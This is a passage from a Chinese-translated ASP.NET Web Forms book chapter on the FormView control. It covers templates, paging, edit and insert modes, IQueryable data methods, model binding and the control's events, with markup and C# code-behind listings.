th:last-child, td:last-child { text-align: right; }
tr.alternate { background-color: lightgray; }
table.formViewTable { border: none;}
table.formViewTable td { text-align: center;}
table.innerTable { width: 100%; }
table.innerTable, table.innerTable td, table.innerTable th {
    border: solid thin black; padding: 5px; text-align: left; }
table.innerTable th { width: 40%;}
table.listViewTable td.price {text-align: right; padding-right: 10px;}
table.listViewTable td input {width: 75px;}
table.listViewTable td.error {color: red; text-align: center;}
```

### 使用 FormView 控件

`FormView` 控件允许你逐页浏览一次显示一个数据对象的序列。它还支持创建、编辑和删除数据对象——但我们将从基本功能开始，向你展示显示和分页功能。由于这是我们描述的第一个能够编辑数据的数据控件，我们将放慢速度，深入细节——这意味着我们将相当深入地介绍这个控件，但理解这个功能将是非常值得的，因为相同的模式也应用于 `ListView` 控件。要开始使用 `FormView` 控件，我们创建了一个名为 `FormView.aspx` 的 Web 表单，你可以在清单 37-4 中看到它。

***清单 37-4***. `FormView.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="FormView.aspx.cs" Inherits="Data.FormView" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
<form id="form1" runat="server">
    <asp:FormView ID="formView" runat="server" CssClass="formViewTable"
            ItemType="Data.Models.Product" SelectMethod="GetProducts"
            AllowPaging="true">
        <ItemTemplate>
            <table class="formViewTable innerTable">
                <tr><th>ID:</th><td><%#: Item.ProductID %></td></tr>
                <tr><th>Name:</th><td><%#: Item.Name %></td></tr>
                <tr><th>Category:</th><td><%#: Item.Category %></td></tr>
                <tr><th>Price:</th><td><%#: Item.Price%></td></tr>
            </table>
        </ItemTemplate>
        <PagerTemplate>
            <asp:Button CommandName="Page" CommandArgument="First" Text="First"
                runat="server" />
            <asp:Button CommandName="Page" CommandArgument="Prev" Text="Prev"
                runat="server" />
            <%= formView.PageIndex %> of <%= formView.PageCount %>
            <asp:Button CommandName="Page" CommandArgument="Next" Text="Next"
                 runat="server" />
            <asp:Button CommandName="Page" CommandArgument="Last" Text="Last"
                 runat="server" />
        </PagerTemplate>
    </asp:FormView>
</form>
</body>
</html>
```

我们用于配置 `FormView` 控件的大部分属性都是之前使用过的。我们使用 `CssClass` 属性将控件生成的外部元素分配给 `formViewTable` 类（稍后会详细介绍），使用 `ItemType` 属性指定模型对象将是 `Product` 类的实例，并使用 `SelectMethod` 属性指定模型对象应从名为 `GetProducts` 的代码隐藏方法中获取。有一个新属性 `AllowPaging`，它会渲染 `PagerTemplate` 的内容，以便用户可以在数据中导航——我们稍后将解释这个模板。

### 定义代码隐藏类

用于向控件提供数据的数据方法与我们在前面章节中创建的方法略有不同，如清单 37-5 所示。

***清单 37-5***. `FormView.aspx.cs` 文件的内容

```
using System.Collections.Generic;
using System.Linq;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class FormView : System.Web.UI.Page {

        public IQueryable<Product> GetProducts() {
            return new Repository().Products.AsQueryable<Product>();
        }
    }
}
```

这里我们返回的是 `IQueryable<Product>`，而不是之前使用的 `IEnumerable<Product>`。



### 排版后的内容

`FormView`控件会在`SelectMethod`属性指定的数据方法未返回`IQueryable<T>`数据序列时抛出异常。（“枚举与查询”侧边栏解释了`IQueryable<T>`接口的用途。）为解决此问题，我们使用 LINQ 的`AsQueryable<T>`方法将仓库返回的`IEnumerable<Product>`转换为`IQueryable<Product>`。

### 枚举与查询

使用 LINQ 时，我们将操作链式组合成如下语句：

```
MyDataMethod().Where(p => p.Category == "Chess").Count();
```

我们调用名为`MyDataMethod`的数据方法，并使用 LINQ 扩展方法对返回的数据对象序列进行操作。每个 LINQ 操作依次执行，如果拆解语句则更为明显：

```
IEnumerable<Product> data = MyDataMethod();
IEnumerable<Product> selected = data.Where(p => p.Category == "Chess");
int count = selected.Count();
```

第一条语句调用名为`MyDataMethod`的数据方法，获取由`IEnumerable<Product>`表示的数据项序列。第二条语句通过枚举第一个序列并选择`Category`属性为`Chess`的`Product`对象，生成第二个序列。第三条语句统计过滤后序列中`Product`对象的数量。

每个 LINQ 操作独立执行，这意味着三个语句分别执行三个不同的步骤：

1. 从数据方法获取所有`Product`对象。
2. 丢弃所有`Category`值不为`Chess`的`Product`对象。
3. 统计剩余的`Product`对象数量。

当数据方法从内存中获取`Product`对象时（如示例应用程序所示），这种方式工作正常。但如果数据方法从数据库获取数据（如 SportsStore 应用程序所示），我们必须传输包含所需数据的整个表或表集合的内容——然后立即丢弃大部分数据，如下所示：

4. SQL 查询：`select * from Products`
5. 丢弃所有`Category`值不为`Chess`的`Product`对象
6. 统计剩余的`Product`对象数量

对于包含大量数据的表，这种方式效率极低。为避免这种查询后丢弃的问题，LINQ 支持`IQueryable<T>`接口，该接口派生自`IEnumerable<T>`，可作为`IEnumerable<T>`的无缝替代品。

`IQueryable<T>`依赖 LINQ 查询的延迟执行（我们在第 3 章中描述过），将 LINQ 运算符合并为单个查询，然后应用于数据存储。对于我们的示例查询，使用`IQueryable<T>`可将三个步骤合并为单个查询：

```
select COUNT(*) from Products where Category = 'Chess'
```

结果相同——我们得到`Chess`类别中`Product`对象的数量，但获取数量的过程在数据库端执行，这意味着我们只传输单个数值，而非表中的所有行。实际使用的查询由`IQueryable<T>`实现决定，这使得所有类型的数据存储都能实现高效的 LINQ 查询。在大多数应用程序项目中，您无需处理甚至无需了解`IQueryable<T>`——只有在使用要求数据方法返回`IQueryable<T>`而非`IEnumerable<T>`的数据控件时才会涉及。

数据控件要求使用`IQueryable<T>`的原因之一是实现高效的数据分页，即仅向用户显示数据序列的一部分。如果不使用`IQueryable<T>`，分页将需要从仓库获取所有数据对象，然后丢弃当前页面之外的数据。

使用`IQueryable<T>`允许我们仅检索将要显示的数据对象。

#### 定义模板

模板用于`FormView`控件的每个功能方面。您可以在表 37-1 中查看`FormView`支持的完整模板集。在初始示例的 Web 表单中，我们使用了两个模板：`ItemTemplate`和`PagerTemplate`，在本章后面演示如何编辑和创建数据对象时，我们将使用其他一些模板。

**表 37-1. FormView 控件定义的模板**

| 名称 | 描述 |
| --- | --- |
| `EditItemTemplate` | 用于编辑数据对象的属性值。 |
| `EmptyDataTemplate` | 当`SelectMethod`属性指定的数据方法未返回任何数据对象时显示。 |
| `FooterTemplate` | 用于在控件下方显示内容。 |
| `HeaderTemplate` | 用于在控件上方显示内容。 |
| `InsertItemTemplate` | 用于创建新的数据对象。 |
| `PagerTemplate` | 用于显示分页控件，仅在`AllowPaging`属性设置为`true`时显示。 |
| `ItemTemplate` | 用于显示数据对象的只读视图。 |

我们为`FormView`控件定义的第一个模板`ItemTemplate`用于向用户显示数据对象。使用模板使我们能够完全自由地决定如何显示数据（以及显示哪些属性和值），我们选择创建一个`table`元素，其中每个`Product`属性显示在单独的行中。

![image](img/sq.jpg) **提示** `FormView`控件——与其他一些模板化数据控件类似——定义了可用于为包含模板的元素应用样式的属性。我们不使用或描述这些属性，而是倾向于通过标准 CSS 选择器将样式应用于我们在模板内定义的元素。对于本章中的示例，我们在`Styles.css`文件中定义了样式，建议您采用类似的方法。

您可以通过启动应用程序并请求`FormView.aspx` Web 表单来查看模板的使用方式，如图 37-1 所示。

![9781430242543_Fig37-01.jpg](img/9781430242543_Fig37-01.jpg)

**图 37-1.** 使用模板通过 FormView 控件显示数据对象

`ItemTemplate`仅实例化一次，因此我们必须小心定义代表数据对象每个方面的元素——例如，没有逐行模板。我们使用标准的数据绑定代码块从数据对象获取值并显示给用户，其中`Item`引用当前数据对象。

我们使用的另一个模板是`PagerTemplate`，用于显示允许数据分页的元素。此模板仅在`AllowPaging`属性设置为`true`时显示，通常包含`Button`或`LinkButton`控件。`Button`控件渲染一个`input`元素，`LinkButton`渲染一个包含提交表单的 JavaScript 的`a`元素。我们在第 38 章中描述这些控件，但目前只需知道它们是支持命令模式的丰富 UI 控件即可，该模式在桌面 UI 开发中很常见。

命令模式是一种无需预先了解将使用的控件即可响应用户交互的方式——这在`PagerTemplate`中很重要，因为`FormView`控件无法洞察我们在模板中放置的内容。这种方法限制我们在模板中只能使用丰富的 UI 控件，并且必须将`CommandName`属性设置为`Page`，将`CommandArgument`属性设置为表 37-2 中显示的值之一。

**表 37-2.**



#### PagerTemplate 支持的丰富 UI CommandArgument 值

| 名称 | 描述 |
| --- | --- |
| `Next` | 移动到序列中的下一个数据对象。 |
| `Prev` | 移动到序列中的上一个数据对象。 |
| `First` | 移动到序列中的第一个数据对象。 |
| `Last` | 移动到序列中的最后一个数据对象。 |

以下是一个 `Button` 控件的示例，我们为其应用了来自 `PagerTemplate` 的 `CommandName` 和 `CommandArgument` 属性：

```
...
<asp:Button CommandName="Page" CommandArgument="First" Text="First" runat="server" />
...
```

当 `Button` 控件生成的 `input` 元素用于提交表单时，`Button` 控件将触发一个事件，通知 `FormView` 控件应前进到下一个数据对象。

![image](img/sq.jpg) **提示** 您可以通过将 `CommandArgument` 属性设置为整数值，创建一个导航到特定数据对象的 `Button`。单击该 `Button` 将导航到由 `SelectMethod` 数据方法返回的数据对象序列中的指定索引。

我们还在 `PagerTemplate` 中添加了代码块，用于显示数据对象在序列中的位置以及序列中的总项目数，如下所示：

```
...
<asp:Button CommandName="Page" CommandArgument="Prev" Text="Prev" runat="server" />
<%= formView.PageIndex %> of <%= formView.PageCount %>
<asp:Button CommandName="Page" CommandArgument="Next" Text="Next" runat="server" />
...
```

`FormView` 控件提供了许多属性，用于获取有关当前显示的数据对象的信息，如表 37-3 所述。

#### 提供当前数据对象信息的 FormView 属性

| 名称 | 描述 |
| --- | --- |
| `PageCount` | 返回数据项的数量。 |
| `PageIndex` | 获取或设置当前数据项在序列中的索引。 |

#### 管理外部元素

默认情况下，`FormView` 控件会生成一个 `table` 元素，模板中的内容作为行插入其中——这被称为*外部表格*。如果您查看请求 `FormView.aspx` Web 窗体时发送到浏览器的 HTML，您将能够看到由 `FormView` 控件创建的外部表格以及我们使用 `ItemTemplate` 模板定义的内部 `table`，如下所示：

```
...
<table class="formViewTable" cellspacing="0" id="formView"
        style="border-collapse:collapse;">
    <tr>
        <td colspan="2">
            <table class="formViewTable innerTable">
                <tr><th>ID:</th><td>0</td></tr>
                <tr><th>Name:</th><td>Kayak</td></tr>
                <tr><th>Category:</th><td>Watersports</td></tr>
                <tr><th>Price:</th><td>275</td></tr>
            </table>
        </td>
    </tr>
    <tr>
        <td colspan="2">
            <input type="submit" name="formView$ctl01$ctl00" value="First" />
            <input type="submit" name="formView$ctl01$ctl01" value="Prev" />
            0 of 9
            <input type="submit" name="formView$ctl01$ctl02" value="Next" />
            <input type="submit" name="formView$ctl01$ctl03" value="Last" />
        </td>
    </tr>
</table>
...
```

在设置模板中内容的样式时，需要稍微注意外部表格——我们通过在 `FormView` 控件上使用 `CssClass` 属性将外部表格分配给一个 CSS 类，并使用模板中 `table` 元素上的 `class` 属性分配另一个类来解决这个问题。我们发现外部表格通常有助于将 `FormView` 内容整合在一起并保持样式一致，但您可以使用 `RenderOuterTable` 属性禁用它，如表 37-4 所示。

#### 控制外部表格元素的 FormView 属性

| 名称 | 描述 |
| --- | --- |
| `RenderOuterTable` | 当为 `true`（默认值）时，`FormView` 会生成一个 `table` 元素，其中来自各个模板的内容作为行包含在内。当为 `false` 时，模板内容将直接添加到页面中。 |

#### 使用 FormView 控件编辑数据

到目前为止，我们对 `FormView` 的使用可以通过明智地使用 `Repeater` 控件轻松实现。`FormView` 控件的真正强大之处在于它支持不同的*数据模式*和*数据编辑*——这是 `Repeater` 控件所不具备的。我们需要使用多个功能来启用数据编辑，因此我们将向您展示标记和代码，然后反向解释它们是如何协同工作的。

首先从代码隐藏文件开始。到目前为止，本书中的所有数据示例都只使用了一个数据方法，我们通过 `SelectMethod` 属性将其与控件关联。为控件提供数据的方法只是数据方法的一种，我们还可以定义创建、修改和删除数据对象的方法。为了探索 `FormView` 控件的模式和编辑功能，我们在代码隐藏文件中添加了方法定义，如清单 37-6 所示。这些方法没有实现代码，但我们将在本章后面回来完成它们。

***清单 37-6***。向 `FormView.aspx.cs` 代码隐藏文件添加数据方法

```
using System.Collections.Generic;
using System.Linq;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class FormView : System.Web.UI.Page {

        public IQueryable<Product> GetProducts() {
            return new Repository().Products.AsQueryable<Product>();
        }

        public void UpdateProduct() {}
        public void DeleteProduct() {}
        public void InsertProduct() {}
    }
}
```

在清单 37-7 中，您可以看到我们对 `FormView.aspx` Web 窗体所做的添加，其中包括新的属性和模板。

***清单 37-7***。向 `FormView.aspx` Web 窗体添加功能

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="FormView.aspx.cs" Inherits="Data.FormView" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
<form id="form1" runat="server">
    <asp:FormView ID="formView" runat="server" CssClass="formViewTable"
            ItemType="Data.Models.Product" SelectMethod="GetProducts"
            UpdateMethod="UpdateProduct" DeleteMethod="DeleteProduct"
            InsertMethod="InsertProduct" DataKeyNames="ProductID"
            AllowPaging="true">
        <ItemTemplate>
            <table class="formViewTable innerTable">
                <tr><th>ID:</th><td><%#: Item.ProductID %></td></tr>
                <tr><th>Name:</th><td><%#: Item.Name %></td></tr>
                <tr><th>Category:</th><td><%#: Item.Category %></td></tr>
                <tr><th>Price:</th><td><%#: Item.Price%></td></tr>
            </table>
        </ItemTemplate>
        <PagerTemplate>
            <asp:Button CommandName="Page" CommandArgument="First" Text="First"
                runat="server" />
            <asp:Button CommandName="Page" CommandArgument="Prev" Text="Prev"
                runat="server" />
            <%= formView.PageIndex %> of <%= formView.PageCount %>
            <asp:Button CommandName="Page" CommandArgument="Next" Text="Next"
                runat="server" />
            <asp:Button CommandName="Page" CommandArgument="Last" Text="Last"
                runat="server" />
        </PagerTemplate>
    </asp:FormView>
</form>
</body>
</html>
```



```asp
<asp:Button CommandName="Page" CommandArgument="Next" Text="Next" runat="server" />
<asp:Button CommandName="Page" CommandArgument="Last" Text="Last" runat="server" />
</PagerTemplate>
<HeaderTemplate>
    <asp:Button CommandName="New" Text="New" runat="server" />
    <asp:Button CommandName="Delete" Text="Delete" runat="server" />
    <asp:Button CommandName="Edit" Text="Edit" runat="server" />
</HeaderTemplate>
<EditItemTemplate>
    <table class="formViewTable innerTable">
        <tr><th>名称：</th>
            <td><input id="name" value="<%# BindItem.Name %>" runat="server" /></td></tr>
        <tr><th>类别：</th>
            <td><input id="category" value="<%# BindItem.Category %>" runat="server"/></td></tr>
        <tr><th>价格：</th>
            <td><input id="price" value="<%# BindItem.Price %>" runat="server"/></td></tr>
        <tr><td colspan="2">
            <asp:Button CommandName="Update" Text="Update" runat="server"
                Visible="<%# formView.CurrentMode == FormViewMode.Edit %>" />
            <asp:Button CommandName="Insert" Text="Insert" runat="server"
                Visible="<%# formView.CurrentMode == FormViewMode.Insert %>"/>
            <asp:Button CommandName="Cancel" Text="Cancel" runat="server" />
            </td>
        </tr>
    </table>
</EditItemTemplate>
</asp:FormView>
</form>
</body>
</html>
```

我们已经尽可能减少了标记的使用，但值得注意的是，即使对于一个简单的示例，要让数据编辑功能正常工作，也需要大量的配置和模板标记。数据控件提供的功能很有用，但可能难以阅读和维护。在接下来的章节中，我们将解释我们所做的补充以及它们所涉及的功能。

要查看我们创建的效果，请启动应用程序并请求 `FormView.aspx` Web 窗体。您将看到控件顶部显示了三个新按钮，分别标记为“新建”、“编辑”和“删除”。如果单击“编辑”按钮，显示将发生变化，以便您可以编辑当前所选数据对象的 `Name`、`Category` 和 `Price` 属性，如图 37-2 所示。

![9781430242543_Fig37-02.jpg](img/9781430242543_Fig37-02.jpg)

图 37-2. 使用 FormView 控件编辑数据

分页控件仍然显示，因此您可以浏览数据序列并选择要编辑的对象。单击“更新”按钮将调用我们在代码隐藏类中定义的 `UpdateProduct` 方法来保存更改，而单击“取消”则放弃更改并返回只读视图。

单击“新建”按钮会显示空字段，可用于创建新的数据对象，如图 37-3 所示。请注意，在创建新项目时，分页控件不会显示。

![9781430242543_Fig37-03.jpg](img/9781430242543_Fig37-03.jpg)

图 37-3. 使用 FormView 控件创建新记录

“插入”按钮将调用我们在代码隐藏类中定义的 `InsertProduct` 方法，将新的数据对象存储到存储库中，而“取消”按钮则放弃输入的数据并返回只读视图。“删除”按钮最为直接——它调用我们在代码隐藏类中定义的 `DeleteProduct` 方法，以便从存储库中删除当前显示的数据对象。

这些数据操作目前无法工作，因为我们尚未实现代码隐藏方法。

在此之前，我们将解释我们在 Web 窗体中所做的每一项补充，以及它们如何将代码隐藏方法与浏览器显示的按钮关联起来。

### 指定数据方法

在上一节中，我们解释了单击 `FormView` 控件显示的按钮如何导致调用代码隐藏类中的方法来执行数据操作，尽管这些方法尚未实现。`FormView` 控件对我们的代码隐藏类没有特殊了解，因此我们在控件声明中添加了属性，以将这些方法与其将用于的数据操作关联起来，如下所示：

```asp
<asp:FormView ID="formView" runat="server" CssClass="formViewTable"
    ItemType="Data.Models.Product" SelectMethod="GetProducts"
    UpdateMethod="UpdateProduct" DeleteMethod="DeleteProduct"
    InsertMethod="InsertProduct" DataKeyNames="ProductID"
    AllowPaging="true">
```

`FormView` 控件——与任何其他数据编辑控件一样——定义了四个用于指定数据方法的属性，如表 37-5 所述。`SelectMethod` 属性受*任何*数据控件支持，但其他属性则不太常见。

表 37-5. 用于指定数据控件数据方法的属性

| 名称 | 描述 |
| --- | --- |
| `SelectMethod` | 调用以从存储库向控件提供数据。 |
| `UpdateMethod` | 当控件需要修改存储库中的数据对象时调用。 |
| `DeleteMethod` | 当控件需要删除存储库中的数据对象时调用。 |
| `InsertMethod` | 当控件需要向存储库添加新的数据对象时调用。 |

我们使用这四个属性来配置 `FormView` 控件，使其使用我们添加到代码隐藏文件中的方法。我们添加的另一个属性是数据编辑功能所必需的，如表 37-6 所述。

表 37-6. 用于指定模型类唯一键的属性

| 名称 | 描述 |
| --- | --- |
| `DataKeyNames` | 一个逗号分隔的属性名称列表，代表模型类的唯一键。 |

我们使用 `DataKeyNames` 来指定 `ProductID` 属性是 `Product` 模型类的唯一键。数据控件使用此属性来唯一标识每个数据对象，没有它，数据编辑功能将无法工作。（但请注意，它们通常会静默失败，将 `null` 数据传递给代码隐藏方法。）

![image](img/sq.jpg) **注意** 如果您忘记应用 `DataKeyNames` 属性，数据编辑功能将无法正常工作。

### 切换编辑模式

在演示控件时，我们向您展示了通过按钮切换的几种不同的操作模式。共有三种模式，每种模式都由 `FormViewMode` 枚举中的一个值表示，如表 37-7 所述。

表 37-7. FormViewMode 值

| 名称 | 描述 |
| --- | --- |
| `ReadOnly` | 这是默认模式，允许用户查看当前数据对象，并且如果 `AllowPaging` 属性为 `true`，则可以浏览数据序列。 |
| `Edit` | 此模式显示 `EditItemTemplate` 模板，并允许用户编辑现有数据对象的属性值。 |
| `Insert` | 此模式显示 `InsertItemTemplate` 模板，并允许用户创建新的数据对象。如果未定义 `InsertItemTemplate`，则将改用 `EditItemTemplate`。 |

我们使用支持命令模式的控件在这些模式之间切换。这些控件可以放置在控件模板内的任何位置，但我们选择了 `HeaderTemplate`，以便我们使用的 `Button` 控件显示在 `FormView` 控件生成的外部表格的顶行。



以下是我们定义的模板：

```
...
<HeaderTemplate>
    <asp:Button CommandName="New" Text="New" runat="server" />
    <asp:Button CommandName="Delete" Text="Delete" runat="server" />
    <asp:Button CommandName="Edit" Text="Edit" runat="server" />
</HeaderTemplate>
...
```

`FormView` 控件需要一组特定的 `CommandName` 属性值来执行数据操作，如表 37-8 所述。（这与我们上次使用的模式不同，上次依赖的是 `CommandName` 和 `CommandArgument` 值的组合——这里我们只使用 `CommandName` 值，但你可以在第 38 章中看到一个同时使用这两个值的示例。）

表 37-8. 用于执行数据操作的 `CommandName` 属性

| 名称 | 描述 |
| --- | --- |
| `New` | 切换到 `Insert` 模式。 |
| `Delete` | 通过 `DeleteMethod` 属性指定的方法删除当前数据对象。 |
| `Edit` | 切换到 `Edit` 模式。 |
| `Update` | 通过 `UpdateMethod` 属性指定的方法将更新后的值应用于当前数据对象。 |
| `Insert` | 通过 `InsertMethod` 属性指定的方法提交新的数据对象。 |
| `Cancel` | 用于放弃当前操作并返回 `ReadOnly` 模式。 |

在下一节定义用于编辑和创建数据对象的模板时，我们将使用 `Update`、`Insert` 和 `Cancel` 命令名称。

### 定义编辑模板

`FormView.aspx` Web 表单的最后一项补充是 `EditItemTemplate` 模板的定义。如表 37-7 所述，如果未定义 `InsertItemTemplate`，`FormView` 控件将使用 `EditItemTemplate` 进行编辑和创建数据。我们希望保持示例简单，因此利用此行为定义了一个单一模板，如下所示：

```
...
<EditItemTemplate>
    <table class="formViewTable innerTable">
        <tr><th>名称：</th>
            <td><input id="name" value="<%# BindItem.Name %>" runat="server" /></td></tr>
        <tr><th>类别：</th>
            <td><input id="category" value="<%# BindItem.Category %>"
                runat="server"/></td></tr>
        <tr><th>价格：</th>
            <td><input id="price" value="<%# BindItem.Price %>"
                runat="server"/></td></tr>
        <tr><td colspan="2">
            <asp:Button CommandName="Update" Text="更新" runat="server"
                Visible="<%# formView.CurrentMode == FormViewMode.Edit %>" />
            <asp:Button CommandName="Insert" Text="插入" runat="server"
                Visible="<%# formView.CurrentMode == FormViewMode.Insert %>"/>
                <asp:Button CommandName="Cancel" Text="取消" runat="server" />
            </td>
        </tr>
    </table>
</EditItemTemplate>
...
```

我们使用该模板生成了另一个 `table` 元素，类似于用于显示数据对象的 `ItemTemplate`。不同之处在于，我们使用了带有代码块的服务器端 `input` 元素来捕获用户数据：

```
...
<input id="name"value="<%# BindItem.Name %>"runat="server" />
...
```

该代码块引用了 `BindItem.Name`：这是一个*双向数据绑定*的示例。到目前为止，我们一直通过使用 `Item` 引用当前数据对象来使用*单向绑定*。这被称为单向绑定，因为它只是将我们指定的属性的当前值插入到 HTML 输出中。

![image](img/sq.jpg) **提示** 应用了 `BindItem` 代码块的控件必须具有 `id` 属性——如果忘记定义，ASP.NET 在解析 Web 表单标记时会报告异常。

双向绑定（即使用 `BindItem` 的绑定）会插入当前值，但也可以被控件用于更新或创建数据对象——这就是为什么我们在显示当前值时在 `ItemTemplate` 模板中使用 `Item`，而在需要执行更新时在 `EditItemTemplate` 中使用 `BindItem`。使用 `BindItem` 不会改变控件呈现的 HTML——它只是指定该控件的值应用于编辑或创建数据项。

![image](img/sq.jpg) **提示** 请注意，我们没有在 `table` 中包含 `ProductID` 属性的行。我们不必允许用户编辑数据对象中的所有字段，限制访问在数据库的主键中尤其有用，因为更改后的值可能会引发问题（甚至可能完全无法更改）。

我们使用了更多的 `Button` 控件来执行数据操作，为 `CommandName` 属性使用了我们在表 37-8 中描述的 `Update`、`Insert` 和 `Cancel` 值，如下所示：

```
...
<asp:Button CommandName="Update" Text="更新" runat="server"
    Visible="<%# formView.CurrentMode == FormViewMode.Edit %>" />
<asp:Button CommandName="Insert" Text="插入" runat="server"
    Visible="<%# formView.CurrentMode == FormViewMode.Insert %>"/>
<asp:Button CommandName="Cancel" Text="取消" runat="server" />
...
```

我们决定使用单一模板来编辑和插入数据对象，这带来的一个后果是，必须确保在 `Edit` 和 `Insert` 模式下只能点击具有适当 `CommandName` 值的按钮——例如，如果在 `Insert` 模式下接收到 `Update` 命令，将会抛出异常。我们通过为 `Button` 元素的 `Visible` 属性使用数据绑定代码块来解决这个问题，将其在响应中的包含与否与 `FormView` 模式关联起来。`FormView` 控件定义了表 37-9 中所示的成员来管理模式。

表 37-9. 用于管理编辑模式的 `FormView` 成员

| 名称 | 描述 |
| --- | --- |
| `CurrentMode` | 返回当前模式，由 `FormViewMode` 中的值表示。 |
| `DefaultMode` | 获取或设置控件启动时的初始模式，由 `FormViewMode` 中的值表示。默认使用 `ReadOnly` 模式，但可以更改，以便控件向用户呈现 `EditItemTemplate` 或 `InsertItemTemplate` 模式。 |
| `ChangeMode(mode)` | 请求控件切换到指定模式，由 `FormViewMode` 中的值表示。如果你想在不使用实现命令模式的丰富 UI 元素的情况下管理控件，此方法非常有用。 |

### 实现数据方法

现在，我们可以将注意力转向在代码隐藏类中实现数据方法，如清单 37-8 所示。

***清单 37-8***。在 `FormView.aspx.cs` 文件中实现数据方法

```
using System.Collections.Generic;
using System.Linq;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class FormView : System.Web.UI.Page {

        public IQueryable<Product> GetProducts() {
            return new Repository().Products.AsQueryable<Product>();
        }

        public void UpdateProduct(int? productID) {
            Repository repo = new Repository();
            Product product = repo.Products
                .Where(p => p.ProductID == productID).FirstOrDefault();
            if (product != null && TryUpdateModel<Product>(product)) {
                repo.SaveProduct(product);
            }
        }

        public void DeleteProduct(int? productID) {
            Repository repo = new Repository();
            Product product = repo.Products
                .Where(p => p.ProductID == productID).FirstOrDefault();
            if (product != null) {
                repo.
```



```csharp
DeleteProduct(product);
}
}
public void InsertProduct() {
    Product product = new Product();
    if (TryUpdateModel<Product>(product)) {
        new Repository().AddProduct(product);
    }
}
}
}
```

我们的数据方法实现以两种方式依赖模型绑定。首先，`UpdateProduct` 和 `DeleteProduct` 方法接受从表单数据中获取的 `int` 值，这些值由模型绑定系统使用 `ProductID` 属性的值进行类型转换。我们使用模型绑定的第二种方式是通过调用 `TryUpdateModel<T>` 方法来更新 `UpdateProduct` 和 `InsertProduct` 方法中的 `Product` 对象。（为什么我们不直接使用模型绑定将 `Product` 对象作为参数传递？请参阅“数据方法中的绑定模型对象”边栏。）

### 数据方法中的绑定模型对象

在清单 37-8 中，我们依赖模型绑定来获取需要创建、编辑或删除的数据模型对象的 `ProductID` 值。您可能想知道为什么我们不更进一步，使用模型绑定来接收一个完整的 `Product` 对象，如下所示：

```csharp
...
public void UpdateProduct(Product product) {
    if (ModelState.IsValid) {
        new Repository().SaveProduct(product);
    }
}
...
```

这种方法在 `Product` 对象来源无关紧要的存储库中有效。本章的示例应用程序就是这种情况——使用由模型绑定系统创建的 `Product` 对象调用 `Repository.SaveProduct` 方法，与使用由存储库创建并获取的 `Product` 对象调用该方法具有相同的效果。

在实际项目中，情况可能会有所不同。例如，Entity Framework 会创建*代理对象*，这些对象派生自模型类，用于跟踪内部状态。使用 Entity Framework 时，从存储库获取模型对象、更新其定义的属性，然后保存更新非常重要——传递由模型绑定系统创建的 `Product` 对象可能会导致一些奇怪的行为。

为了避免这个问题，我们只使用模型绑定来获取 `ProductID` 值；这使我们能够从存储库中检索相应的 `Product` 对象，使用 `TryUpdateModel` 方法对该对象应用我们的编辑，然后将其传递回存储库，如下所示：

```csharp
...
public void UpdateProduct(int? productID) {
    Repository repo = new Repository();
    Product product = repo.Products
        .Where(p => p.ProductID == productID).FirstOrDefault();
    if (product != null && TryUpdateModel<Product>(product)) {
        repo.SaveProduct(product);
    }
}
...
```

关于存储库如何运作，并没有硬性规定，您会遇到编码偏好和数据存储的无数组合——这就是我们默认采用这种方法的原因。即使是将其数据存储在内存中的存储库，也可能会在某一天被修改为使用像 Entity Framework 这样的系统，如果您开始将不是它创建的 `Product` 对象添加到存储库中，它就会出问题。

请注意，我们不必像在第 34 章中那样为模型绑定值指定来源——数据控件会设置内部的 `Page` 属性，以确保模型绑定中使用的数据值来自正确的位置，我们只需使用一个参数调用 `TryUpdateModel`。在第 34 章中，我们解释了模型绑定仅更新存在数据值的模型属性。这与我们使用模板来限制用户可以修改或指定的属性的方式完美契合，使我们能够有选择地更新模型对象属性。

我们可以通过启动应用程序、请求 `FormView.aspx` Web 窗体并使用 `FormView` 控件来测试数据方法的实现。

我们的编辑和插入操作将更新和创建数据对象，并且，如图 37-4 所示，删除对象。

![9781430242543_Fig37-04.jpg](img/9781430242543_Fig37-04.jpg)

图 37-4. 使用 `FormView` 控件删除数据对象

每次数据操作后，`FormView` 控件都会调用由 `SelectMethod` 属性指定的方法，以确保显示的数据是最新的（并反映我们所做的更改）。

### 理解 FormView 事件

`FormView` 控件定义了一系列事件，这些事件响应用户交互而触发，如表 37-10 所述。

表 37-10. `FormView` 控件定义的事件

| 名称 | 描述 |
| --- | --- |
| `ItemCreated` | 当创建新的数据对象时触发。 |
| `ItemDeleting` | 当“删除”按钮被点击但数据对象尚未被删除时触发。此事件的处理程序会收到一个 `FormViewDeleteEventArgs` 对象，并可以通过将 `Cancel` 属性设置为 `true` 来阻止删除。 |
| `ItemDeleted` | 在数据对象被删除后触发。 |
| `ItemInserting` | 当“插入”按钮被点击但新的数据对象尚未被创建时触发。此事件的处理程序会收到一个 `FormViewInsertEventArgs` 对象，并可以通过将 `Cancel` 属性设置为 `true` 来阻止创建新的数据对象。 |
| `ItemInserted` | 当创建新的数据对象时触发。 |
| `ItemUpdating` | 当“更新”按钮被点击但数据对象尚未被更新时触发。此事件的处理程序会收到一个 `FormViewUpdateEventArgs` 对象，并可以通过将 `Cancel` 属性设置为 `true` 来阻止更新。 |
| `ItemUpdated` | 当数据对象已被更新时触发。 |
| `ModeChanging` | 当 `FormView` 的模式即将更改时触发。此事件的处理程序会收到一个 `FormViewModeEventArgs` 对象，并可以通过将 `Cancel` 属性设置为 `true` 来阻止模式更改。当用户退出 `Edit` 或 `Insert` 模式时，`CancelingEdit` 属性为 `true`，通常不应取消这些转换。 |
| `ModeChanged` | 当 `FormView` 的模式已更改时触发。 |
| `PageIndexChanging` | 在分页控件被点击后但在选定的数据对象显示之前触发。此事件的处理程序会收到一个 `FormViewPageEventArgs` 对象，并可以通过将 `Cancel` 属性设置为 `true` 来取消分页。 |
| `PageIndexChanged` | 在分页发生并且已选择新的数据对象后触发。 |

